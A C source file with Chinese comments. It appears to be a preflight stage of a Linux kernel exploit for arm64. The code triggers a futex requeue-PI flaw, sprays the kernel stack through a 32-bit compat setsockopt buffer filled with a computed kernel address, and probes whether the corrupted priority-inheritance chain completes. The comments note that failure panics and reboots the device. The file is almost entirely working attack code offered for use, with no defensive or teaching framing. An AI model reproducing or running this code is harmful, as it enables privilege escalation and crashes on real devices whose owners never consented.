/* glk32_pre.c — 32 位 compat MCAST 载体预检
 *
 * 目的：64 位下 IPv4/IPv6/pselect 三个载体窗口都实测不命中，只剩
 * (0x260,0x2a8] 这段最可疑，而它只能由 compat 载体覆盖：
 *   32 位进程 setsockopt(SOL_IP, 46, len=0x104)
 *     -> ip_setsockopt 的 compat 分支，0x104 缓冲区在 ip sp+0x128
 *     -> B = S - 0x288，窗口 [S-0x288, S-0x184)
 *
 * 预检：整块缓冲区填 empty_zero_page（确定全零），触发 PI 链。
 *   - 链干净走完 => A 在这个窗口里
 *   - 链卡死     => A 不在这里（会在 ~30s 后 RCU stall panic 自动重启）
 *
 * 用法: GLK_SLIDE=0x... GLK_ZL_OFF=0x2d3a000 ./glk32_pre
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <asm/unistd.h>
#include <time.h>
#include <unistd.h>

#ifndef FUTEX_WAIT_REQUEUE_PI
#define FUTEX_WAIT_REQUEUE_PI 11
#endif
#ifndef FUTEX_CMP_REQUEUE_PI
#define FUTEX_CMP_REQUEUE_PI 12
#endif
#ifndef FUTEX_LOCK_PI
#define FUTEX_LOCK_PI 6
#endif
#ifndef FUTEX_UNLOCK_PI
#define FUTEX_UNLOCK_PI 7
#endif

#define KIMAGE_TEXT_BASE 0xffffffc008000000ULL

static uint32_t f_wait, f_pi_target, f_pi_chain;
static volatile int waiter_ready, waiter_waiting, owner_started;
static volatile int owner_chain_done, route_done;
static volatile int consume_go, consume_done;
static volatile int waiter_tid;

static uint64_t g_base;      /* 内核镜像基址 */
static uint64_t g_z;         /* 零区地址（empty_zero_page 或 hyp_bss） */

static long futex_op(uint32_t *u, int op, uint32_t val,
                     const struct timespec *to, uint32_t *u2, uint32_t v3) {
  return syscall(SYS_futex, u, op, val, to, u2, v3);
}

static long sched_setattr_tid(int tid, int nice_value) {
  struct {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
  } attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = 3;  /* SCHED_BATCH */
  attr.sched_nice = nice_value;
  errno = 0;
  return syscall(__NR_sched_setattr, tid, &attr, 0);
}

static void pin_cpu(int cpu) {
  cpu_set_t set;
  CPU_ZERO(&set);
  CPU_SET(cpu, &set);
  sched_setaffinity(0, sizeof(set), &set);
}

static void *consumer_thread(void *arg) {
  (void)arg;
  pin_cpu(1);
  int seen = 0;
  int nice_seq = 0;
  while (1) {
    int seq = consume_go;
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }
    seen = seq;
    int tid = waiter_tid;
    int calls = 0;
    while (consume_go == seq) {
      int nice = (nice_seq++ % 19) + 1;
      long r = sched_setattr_tid(tid, nice);
      if (r != 0) {
        /* 目标线程还没就绪时重试一次 */
        struct timespec ft = {0, 50000000};
        errno = 0;
        if (futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, &ft, NULL, 0) == 0) {
          futex_op(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
          r = 0;
        }
      }
      __sync_fetch_and_add((int *)&consume_done, 1);
      if (++calls >= 1) {
        consume_go = 0;
        break;
      }
    }
  }
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  int tid = (int)syscall(SYS_gettid);
  sched_setattr_tid(tid, 19);
  long r = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (r != 0) fprintf(stderr, "owner lock target errno=%d\n", errno);
  while (!waiter_ready) usleep(1000);
  owner_started = 1;
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  owner_chain_done = 1;
  while (1) sleep(1);
  return NULL;
}

/* 用 compat 载体铺一块全 Z 的缓冲区并触发一次链 */
static int compat_plant_and_fire(int fd, uint64_t z, int *completed) {
  unsigned char buf[0x104];
  for (int i = 0; i + 8 <= (int)sizeof(buf); i += 8) memcpy(buf + i, &z, 8);
  memset(buf + (sizeof(buf) & ~7UL), 0, sizeof(buf) & 7);
  errno = 0;
  int r = setsockopt(fd, 0 /*SOL_IP*/, 46, buf, sizeof(buf));
  int e = errno;
  int before = consume_done;
  consume_go = 1;
  int done = 0;
  for (unsigned long spin = 0; spin < 400000000UL; spin++) {
    __asm__ volatile("yield" ::: "memory");
    if (consume_done > before) {
      done = 1;
      break;
    }
  }
  consume_go = 0;
  printf("compat plant: setopt=%d/%d chain=%s\n", r, e,
         done ? "done" : "STUCK");
  fflush(stdout);
  *completed = done;
  return r;
}

static void *waiter_thread(void *arg) {
  (void)arg;
  waiter_tid = (int)syscall(SYS_gettid);
  pin_cpu(0);
  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0)
    fprintf(stderr, "waiter lock chain errno=%d\n", errno);
  waiter_ready = 1;
  while (!owner_started) usleep(1000);
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  ts.tv_sec += 1;
  waiter_waiting = 1;
  errno = 0;
  long r = futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts, &f_pi_target, 0);
  printf("waiter wait ret=%ld errno=%d\n", r, errno);
  fflush(stdout);

  int fd = socket(AF_INET, SOCK_STREAM, 0);
  if (fd < 0) {
    printf("socket errno=%d\n", errno);
    route_done = 1;
    return NULL;
  }
  int completed = 0;
  compat_plant_and_fire(fd, g_z, &completed);
  close(fd);
  if (completed)
    printf("PREFLIGHT PASSED: A 在 compat 窗口 [S-0x288, S-0x184) 内\n");
  else
    printf("PREFLIGHT STUCK: A 不在 compat 窗口内\n");
  fflush(stdout);
  route_done = 1;
  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!owner_chain_done) usleep(1000);
  return NULL;
}

int main(void) {
  const char *slide_env = getenv("GLK_SLIDE");
  const char *zl_env = getenv("GLK_ZL_OFF");
  if (!slide_env || !slide_env[0] || !zl_env || !zl_env[0]) {
    fprintf(stderr, "need GLK_SLIDE and GLK_ZL_OFF\n");
    return 1;
  }
  uint64_t slide = strtoull(slide_env, NULL, 0);
  uint64_t zl_off = strtoull(zl_env, NULL, 0);
  g_base = KIMAGE_TEXT_BASE + slide;
  g_z = g_base + zl_off;
  printf("glk32: base=%016llx z=%016llx\n", (unsigned long long)g_base,
         (unsigned long long)g_z);
  fflush(stdout);

  pthread_t waiter, owner, consumer;
  pthread_create(&waiter, NULL, waiter_thread, NULL);
  pthread_create(&owner, NULL, owner_thread, NULL);
  pthread_create(&consumer, NULL, consumer_thread, NULL);
  while (!waiter_waiting || !owner_started) usleep(1000);
  usleep(50000);
  errno = 0;
  long punch = futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                        &f_pi_target, 0);
  printf("punch ret=%ld errno=%d\n", punch, errno);
  fflush(stdout);
  while (!route_done) usleep(5000);
  printf("done\n");
  return 0;
}
